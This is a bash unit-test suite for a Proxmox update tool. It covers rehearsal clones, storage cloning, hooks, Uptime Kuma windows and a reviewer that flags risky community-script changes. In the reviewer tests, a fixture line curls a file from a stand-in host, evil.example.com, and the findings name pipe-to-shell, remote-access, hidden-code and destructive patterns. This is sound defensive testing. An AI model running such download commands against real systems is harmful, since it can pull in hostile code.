#!/bin/bash
# Unit tests: rehearsal, hooks, Uptime Kuma, community script review. Run it alone: bash tests/run.sh helpers
. "${BASH_SOURCE[0]%/*}/../unit.sh"

echo "== rehearsal clone config"
RHC=$(printf '%s\n' 'arch: amd64' 'cores: 8' 'description: autoupdate pre-update snapshot%0A' 'features: nesting=1' 'hostname: beta' \
    'hookscript: local:snippets/x.sh' 'lxc.mount.entry: /dev/dri dev/dri none bind,optional,create=dir' 'lxc.cgroup2.devices.allow: c 226:* rwm' \
    'memory: 16000' 'meta: rtime=1,uid=x' 'mp0: local-lvm:vm-102-disk-1,mp=/data,size=100G' 'mp1: /srv/photos,mp=/photos' 'dev0: /dev/dri/card0' \
    'net0: name=eth0,bridge=vmbr0,ip=192.168.10.130/24,type=veth' 'onboot: 1' 'ostype: ubuntu' 'rootfs: local-lvm:vm-102-disk-0,size=500G' \
    'snaptime: 1796006106' 'startup: order=2' 'tags: web;prod' 'unprivileged: 1' '[other-snap]' 'net1: x' | TAG_PREFIX=patchpilot rh_config 102 9999 beta)
eq "rehearsal config: disks renamed" "rootfs: local-lvm:vm-9999-disk-0,size=500G|mp0: local-lvm:vm-9999-disk-1,mp=/data,size=100G" "$(grep -E '^(rootfs|mp0):' <<<"$RHC" | sort -r | paste -sd'|')"
eq "rehearsal config: nothing that reaches the outside or production" "" "$(grep -E '^(net[0-9]|mp1|dev0|hookscript|lxc.mount|onboot: 1|startup|meta|snaptime)' <<<"$RHC")"
eq "rehearsal config: kept" "4" "$(grep -cE '^(arch|cores|memory|lxc.cgroup2.devices.allow): ' <<<"$RHC")"
eq "rehearsal config: identity" "hostname: beta-rehearsal|onboot: 0|tags: patchpilot-rehearsal;patchpilot-exclude" "$(grep -E '^(hostname|onboot|tags):' <<<"$RHC" | paste -sd'|')"
eq "rehearsal config: one description, ours" "1|1" "$(grep -c '^description:' <<<"$RHC")|$(grep -c 'rehearsal clone of CT102' <<<"$RHC")"
eq "rehearsal config: stops at the next snapshot section" "0" "$(grep -c 'net1' <<<"$RHC")"
eq "rehearsal config: ZFS subvol renamed too" "rootfs: zfs1:subvol-9999-disk-0,size=8G" "$(printf 'rootfs: zfs1:subvol-102-disk-0,size=8G\n' | TAG_PREFIX=patchpilot rh_config 102 9999 beta | grep '^rootfs')"

echo "== rehearsal on ZFS (zfs clone of the snapshot) and LVM-thin"
eq "rh_clone_name: vm-, subvol-; another ID's disk untouched" "vm-9999-disk-1|subvol-9999-disk-0|vm-1020-disk-0" \
   "$(rh_clone_name 102 9999 vm-102-disk-1)|$(rh_clone_name 102 9999 subvol-102-disk-0)|$(rh_clone_name 102 9999 vm-1020-disk-0)"
RZ=$(mktemp -d); mkdir -p "$RZ/lxc"
rzc() { ( PP_PVE_DIR=$RZ; log() { echo "LOG $*"; }; zfs() { echo "ZFS $*" >>"$RZ/calls"; [ "$1" = get ] && echo "${ZFS_QUOTA:-53687091200}"; [ "$1" != clone ] || [ -z "${ZFS_FAIL:-}" ]; }
          lvcreate() { echo "LVCREATE $*" >>"$RZ/calls"; [ -z "${LV_FAIL:-}" ]; }; lvremove() { echo "LVREMOVE $*" >>"$RZ/calls"; }
          rh_clone 102 patchpilot-1; echo "rc=$? id=$RH_ID" ) }
: >"$RZ/calls"; out=$(rzc)
eq "rh_clone (zfs + lvm disks): ok, next free ID" "rc=0 id=9999" "$(tail -n 1 <<<"$out")"
eq "rh_clone: zfs clone of the snapshot, with the subvol's refquota" "ZFS clone -o refquota=53687091200 zfs1/subvols/subvol-102-disk-0@patchpilot-1 zfs1/subvols/subvol-9999-disk-0" "$(grep 'ZFS clone' "$RZ/calls")"
eq "rh_clone: thin snapshot for the LVM disk" "LVCREATE -s -kn -n vm-9999-disk-1 pve/snap_vm-102-disk-1_patchpilot-1" "$(grep LVCREATE "$RZ/calls")"
eq "rh_clone: clone config points at the clones" "rootfs: zfs1:subvol-9999-disk-0,size=50G|mp0: local-lvm:vm-9999-disk-1,mp=/x,size=4G" "$(grep -E '^(rootfs|mp0):' "$RZ/lxc/9999.conf" | paste -sd'|')"
: >"$RZ/calls"; rm -f "$RZ/lxc/9999.conf"; out=$(LV_FAIL=1 rzc)
eq "rh_clone: second disk fails -> rc 1, the zfs clone destroyed, no config" "rc=1|ZFS destroy zfs1/subvols/subvol-9999-disk-0|no" \
   "$(tail -n 1 <<<"$out" | cut -d' ' -f1)|$(grep 'ZFS destroy' "$RZ/calls")|$([ -e "$RZ/lxc/9999.conf" ] && echo yes || echo no)"
: >"$RZ/calls"; out=$(ZFS_QUOTA=0 rzc)
eq "rh_clone: no refquota (0 = none) -> plain clone" "ZFS clone zfs1/subvols/subvol-102-disk-0@patchpilot-1 zfs1/subvols/subvol-9999-disk-0" "$(grep 'ZFS clone' "$RZ/calls")"
rm -rf "$RZ"
eq "rh_supported: zfs + lvm-thin guest, apt -> yes; apk -> no; dir storage -> no" "0 1 1" \
   "$(rh_supported 102 apt-get; echo -n "$? "; rh_supported 102 apk; echo -n "$? "; (guest_storages() { echo local; }; rh_supported 102 apt-get; echo $?))"

echo "== vzdump fallback to Proxmox Backup Server"
vf() { ( log() { :; }; g_cfg() { printf 'rootfs: local-lvm:vm-102-disk-0,size=8G\n'; }; vzdump_list() { echo "$VZDUMP_STORAGE:backup/x"; }
         vzdump() { echo "VZDUMP $*" >"$PP_STATE_DIR/vz"; }; snap=""; VZDUMP_STORAGE=$1; vzdump_fallback 102; cat "$PP_STATE_DIR/vz"; echo "snap=$snap" ) }
eq "vzdump to a dir storage: zstd" "1" "$(vf local | grep -c -- '--compress zstd')"
eq "vzdump to PBS: no --compress (PBS compresses itself); backup recorded" "0|snap=pbs1:backup/x" "$(o=$(vf pbs1); echo "$(grep -c -- '--compress' <<<"$o")|$(tail -n 1 <<<"$o")")"
eq "notes block: rehearsal-failed" "**pve-patchpilot** 🧪 held: the update failed its rehearsal (this guest was not changed) · w" "$(notes_block 'ct=1 name=x status=rehearsal-failed reason="r"' w '' | sed -n 2p)"

echo "== review fixes (2)"
eq "os_update online apt: refresh, no --no-download" "1|0" "$(o=$(ou 0 apt-get 1 | grep -v '^pp_'); echo "$(grep -c 'pp_fetch pp_apt_fetch -y -d full-upgrade && apt-get -y full-upgrade' <<<"$(ou 0 apt-get 1)")|$(grep -c -- '--no-download' <<<"$o")")"
eq "os_update offline apt: no index refresh" "0|0" "$(o=$(ou 1 apt-get 1); echo "$(grep -cE 'apt-get -qq? update|pp_fetch' <<<"$o")|$(grep -c -- '--no-download' <<<"$o")")"
eq "os_update offline apt security: no refresh" "0|1" "$(o=$(ou 1 apt-get security); echo "$(grep -cE 'apt-get -qq? update|pp_fetch' <<<"$o")|$(grep -c -- 'install --only-upgrade' <<<"$o")")"
eq "os_update offline dnf: cache only + excludes" "dnf -y upgrade -C --exclude=libfoo" "$(ou 1 dnf 1 libfoo)"
eq "os_update online dnf security" "pp_fetch dnf -y upgrade --security --downloadonly --refresh && dnf -y upgrade --security" "$(ou 0 dnf security | tail -n 1)"
eq "os_update online dnf: a held major's newest same-major version is fetched and installed first" \
   "pp_fetch dnf -y upgrade --downloadonly --refresh nginx-1.2 && pp_fetch dnf -y upgrade --downloadonly --refresh --exclude=nginx && dnf -y upgrade nginx-1.2 && dnf -y upgrade --exclude=nginx" \
   "$(MAJOR_TARGETS=nginx-1.2 MAJOR_EXCLUDE=nginx ou 0 dnf 1 | tail -n 1)"
eq "bisect final round keeps the quarantine holds" "libq libsus" "$( (log() { :; }; base=/dev/null; HELD_NAMES=libq; BISECT_ROUNDS=0; bisect_reset() { :; }; health_wait() { return 0; }
    os_update() { echo "$4" >"$PP_STATE_DIR/ou"; }; RUN_DIR=$(mktemp -d); bisect_try_without 100 apt-get libsus; cat "$PP_STATE_DIR/ou"; rm -rf "$RUN_DIR") )"

echo "== commands before and after an update (hooks.sh)"
# gsh = the guest: "bad*" fails; everything that happens is a line in $HL
hk() { # PRE POST SCRIPT -> what happened, |-separated
    ( HL=$(mktemp); GL=CT; OS_UPDATE=1; APPS=(); APPS_DEFER=0; PRE_UPDATE=$1; POST_UPDATE=$2; HOOK_OPEN=0; HOOK_PRE_DONE=0; HSTATE=running
      log() { :; }; notice() { echo "notice ${1%%:*}" >>"$HL"; }; g_status() { echo "$HSTATE"; }; g_kind() { echo lxc; }; g_cli() { echo true; }
      lvm_quiet() { echo rollback >>"$HL"; }; gsh() { echo "$2" >>"$HL"; [[ $2 != bad* ]]; }
      health_wait() { echo health >>"$HL"; }; major_pin_apply() { :; }; wait_booted() { :; }; os_update() { echo update >>"$HL"; }
      ( eval "$3" ); paste -sd'|' "$HL"; rm -f "$HL" ) }
eq "hooks: before, after (once, although the exit trap follows)" "pre|update|post|health" "$(hk pre post 'hook_pre 1 a; os_update; hook_post 1; health_wait')"
eq "hooks: an early exit still runs the second command" "pre|post" "$(hk pre post 'hook_pre 1 a; exit 0')"
eq "hooks: a failed first command: rc 1, then the second" "badpre|rc=1|post" "$(hk badpre post 'hook_pre 1 a || echo rc=1 >>"$HL"; hook_post 1')"
eq "hooks: after a rollback the second command runs again" "pre|post|health|rollback|post" "$(hk pre post 'hook_pre 1 a; hook_post 1; health_wait; rollback 1 s 1; hook_post 1')"
eq "hooks: a rollback without a first run (stopped guest that failed to start): nothing" "rollback" "$(hk pre post 'rollback 1 s 0; hook_post 1')"
eq "hooks: each bisect round, before its health check" "pre|rollback|update|post|health|rollback|update|post|health" \
   "$(hk pre post 'snap=s; base=/dev/null; RUN_DIR=/tmp; HELD_NAMES=""; BISECT_ROUNDS=0; os_update() { echo update >>"$HL"; }; hook_pre 1 a; HOOK_OPEN=0; RUN_DIR=$(mktemp -d); bisect_try_without 1 apt-get x; bisect_try_without 1 apt-get y; rm -rf "$RUN_DIR"')"
eq "hooks: a failed second command is a notice, rc 0; quiet in a clone" "pre|badpost|notice post-update|rc=0|pre|badpost" \
   "$(hk pre badpost 'hook_pre 1 a; hook_post 1; echo rc=$? >>"$HL"')|$(hk pre badpost 'hook_pre 1 a; hook_post 1 quiet')"
eq "hooks: not in a stopped guest; only one of the two set" "pre|pre|post" "$(hk pre post 'hook_pre 1 a; HSTATE=stopped; hook_post 1')|$(hk pre '' 'hook_pre 1 a; hook_post 1')|$(hk '' post 'hook_pre 1 a; hook_post 1')"
hd() { ( PRE_UPDATE=$1; POST_UPDATE=""; OS_UPDATE=$2; APPS=(${4:+"$4"}); APPS_DEFER=${5:-0}; hook_due "$3" && echo y || echo n ); }
eq "hook_due: pending, none, OS_UPDATE=0, apps, apps deferred, not configured" "y n n y n n" "$(hd x 1 3) $(hd x 1 0) $(hd x 0 3) $(hd x 1 0 pihole) $(hd x 1 0 pihole 1) $(hd '' 1 3)"
eq "config: PRE_UPDATE/POST_UPDATE per guest only" "PRE_UPDATE='a > b && c'|1" "$(cf guest "PRE_UPDATE='a > b && c'")|$(cf global 'PRE_UPDATE=x' | grep -c 'per-guest setting')"

echo "== Uptime Kuma maintenance windows (kuma.py, kuma.sh; the real thing: tests/kuma-test.sh)"
KP() { python3 -I -c 'import sys; sys.path.insert(0, sys.argv[1]); import kuma; from datetime import datetime; exec(sys.argv[2])' "$LIB" "$1"; }
eq "kuma: Socket.IO packets" "[('ping', None, None), ('ack', 12, [{'ok': True}]), ('event', None, ['info', 1]), ('other', None, '40{}')]" \
   "$(KP 'print(kuma.parse_packets("2\x1e4312[{\"ok\":true}]\x1e42[\"info\",1]\x1e40{}"))')"
eq "kuma: by name (all with it), by number, a name that is a number wins, unknown" "([1, 3, 2, 4], ['x', '9'])" \
   "$(KP 'print(kuma.find_monitors({"1":{"name":"A"},"2":{"name":"B"},"3":{"name":"A"},"4":{"name":"7"}}, ["A","2","7","x","9","A"]))')"
eq "kuma: only our own ended windows are cleaned up" "[5]" \
   "$(KP 'print(kuma.ended_windows({"5":{"title":"pve-patchpilot: a","status":"ended"},"6":{"title":"pve-patchpilot: b","status":"under-maintenance"},"7":{"title":"mine","status":"ended"}}))')"
eq "kuma: window in UTC, from a minute ago, across midnight" "['2026-12-23T22:59:00', '2026-12-24T01:00:00'] UTC" \
   "$(KP 'w=kuma.window("t",120,datetime(2026,12,23,23,0)); print(w["dateRange"], w["timezoneOption"])')"
KS=$( log() { echo "$*"; }; sleep() { :; }; KUMA_URL=http://127.0.0.1:9; KUMA_WIN=x; kuma_start t; echo "none:$KUMA_WIN"; kuma_start t A; echo "win=$KUMA_WIN rc=$?"; kuma_stop 5 0; kuma_stop ""; echo "rc=$?" )
eq "kuma: unreachable -> a warning each time, never an error" "none:|1|win= rc=0|1|rc=0" \
   "$(sed -n 1p <<<"$KS")|$(grep -c 'WARN: Uptime Kuma: no maintenance window:.*alerts stay on' <<<"$KS")|$(grep '^win' <<<"$KS")|$(grep -c 'could not close maintenance window 5.*ends by itself' <<<"$KS")|$(tail -n 1 <<<"$KS")"

echo "== helper script review (scriptdiff.py)"
SD() { python3 -I "$LIB/scriptdiff.py" "$1" "$2" ${4:+"$4"} <"$PP_FIXTURES/helperdiff/$3.json" | python3 -I -c 'import json,sys; d=json.load(sys.stdin); print(d["risk"], d["files"], d["added"]); [print("H", x.split(" (")[0]) for x in d["hold"]]; [print("I", x.split(" (")[0]) for x in d["info"]]' | paste -sd'|'; }
eq "benign change in the app's script: nothing"          "none 1 2" "$(SD ct/homarr.sh '' benign)"
eq "files outside OWN/SHARED are ignored"                "none 1 2" "$(SD ct/homarr.sh misc/ benign)"
eq "a new host in the app's own script holds"            "hold 1 1|H new download host evil.example.com|H pipe to a shell" "$(SD install/ '' benign)"
eq "a new host in shared code is info only"              "hold 1 1|H pipe to a shell|I new download host evil.example.com" "$(SD '' install/ benign)"
eq "risky own script: everything holds" "hold 2 6|H new download host cdn.newhost.example|H pipe to a shell|H remote access|H hidden code|H pipe to a shell|H destructive" "$(SD ct/homarr.sh misc/ risky)"
eq "community-scripts loading its own code is not flagged" "none 1 1" "$(SD '' misc/ risky)"
OLDD=$(mktemp -d); mkdir -p "$OLDD/install"; echo 'curl https://evil.example.com/old.tgz' >"$OLDD/install/other.sh"
eq "a host the old file already used is not new"         "hold 1 1|H pipe to a shell" "$(SD install/ '' benign "$OLDD")"
rm -rf "$OLDD"
eq "a matched file without a patch (too large for GitHub) -> hold" "hold|cannot review ct/x.sh: GitHub sent no diff for it" \
   "$(echo '{"files":[{"filename":"ct/x.sh","status":"modified","changes":4000}]}' | python3 -I "$LIB/scriptdiff.py" ct/x.sh '' | python3 -I -c 'import json,sys; d=json.load(sys.stdin); print(d["risk"]); print(d["hold"][0].split(" (")[0])' | paste -sd'|')"
eq "300 files listed (GitHub's limit) -> hold" "hold" \
   "$(python3 -c 'import json; print(json.dumps({"files":[{"filename":"misc/f%d.sh" % i,"status":"modified","changes":1,"patch":"@@\n+x"} for i in range(300)]}))' | python3 -I "$LIB/scriptdiff.py" ct/x.sh misc/ | python3 -I -c 'import json,sys; print(json.load(sys.stdin)["risk"])')"
eq "no file list (rate limit) -> hold"                   "hold|GitHub returned no file list" "$(echo '{"message":"API rate limit exceeded"}' | python3 -I "$LIB/scriptdiff.py" ct/x.sh '' | python3 -I -c 'import json,sys; d=json.load(sys.stdin); print(d["risk"]); print(d["hold"][0].split(" (")[0])' | paste -sd'|')"

echo "== helper review in the pipeline (helper_review)"
hr() { # STATE ACK FIXTURE [NEWPVESHA] -> "rc|summary-lines|info-lines|ack"
    ( log() { :; }; RUN_DIR=$(mktemp -d); GL=CT; HELPER_REVIEW=1; HELPER_ACK=$2; rm -rf "$PP_STATE_DIR/helper"
      [ -n "$1" ] && { mkdir -p "$PP_STATE_DIR/helper"; echo "$1" >"$PP_STATE_DIR/helper/100.sha"; }
      FX=$3; gh_api() { cat "$PP_FIXTURES/helperdiff/$FX.json"; }; curl() { return 22; }
      helper_review 100 ct/homarr.sh "https://raw.githubusercontent.com/community-scripts/ProxmoxVE/${4:-newpvesha000000} https://raw.githubusercontent.com/community-scripts/core/newcoresha00000"
      r=$?; printf '%s|%s|%s|%s' "$r" "$(grep -c '  - ' <<<"$HR_SUMMARY")" "$(grep -c '  - ' <<<"$HR_INFO")" "$(helper_review_ack)"; rm -rf "$RUN_DIR" "$PP_STATE_DIR/helper" ) }
hr3() { hr "$@" | cut -d'|' -f1-3; }
eq "helper review: first run on a guest only records"     "0|0|0" "$(hr3 '' '' risky)"
eq "helper review: risky own-script change holds"         "1|6|0" "$(hr3 'oldpvesha00000 oldcoresha00000' '' risky)"
eq "helper review: HELPER_ACK with the new commit runs it (old-style ack)" "0|0|0" "$(hr3 'oldpvesha00000 oldcoresha00000' 'newpvesha000 newcoresha00' risky)"
eq "helper review: unchanged commits, nothing to review"  "0|0|0" "$(hr3 'newpvesha000000 newcoresha00000' '' risky)"
HTOK=$(hr 'oldpvesha00000 oldcoresha00000' '' risky | cut -d'|' -f4)
okm() { if [[ $3 =~ $2 ]]; then pass=$((pass + 1)); printf '  ok   %s\n' "$1"; else fail=$((fail + 1)); printf '  FAIL %s\n       expected to match: %s\n       actual: %s\n' "$1" "$2" "$3"; fi; }
okm "helper review: the ack names the findings (one token per repository)" '^pro[0-9a-f]{10}( cor[0-9a-f]{10})?$' "$HTOK"
eq "helper review: the ack still holds when the cooldown commit moved on" "0|0|0" "$(hr3 'oldpvesha00000 oldcoresha00000' "$HTOK" risky newpvesha111111)"
eq "helper review: same findings next night -> same token (one notice, not one per night)" "$HTOK" "$(hr 'oldpvesha00000 oldcoresha00000' '' risky newpvesha222222 | cut -d'|' -f4)"

finish
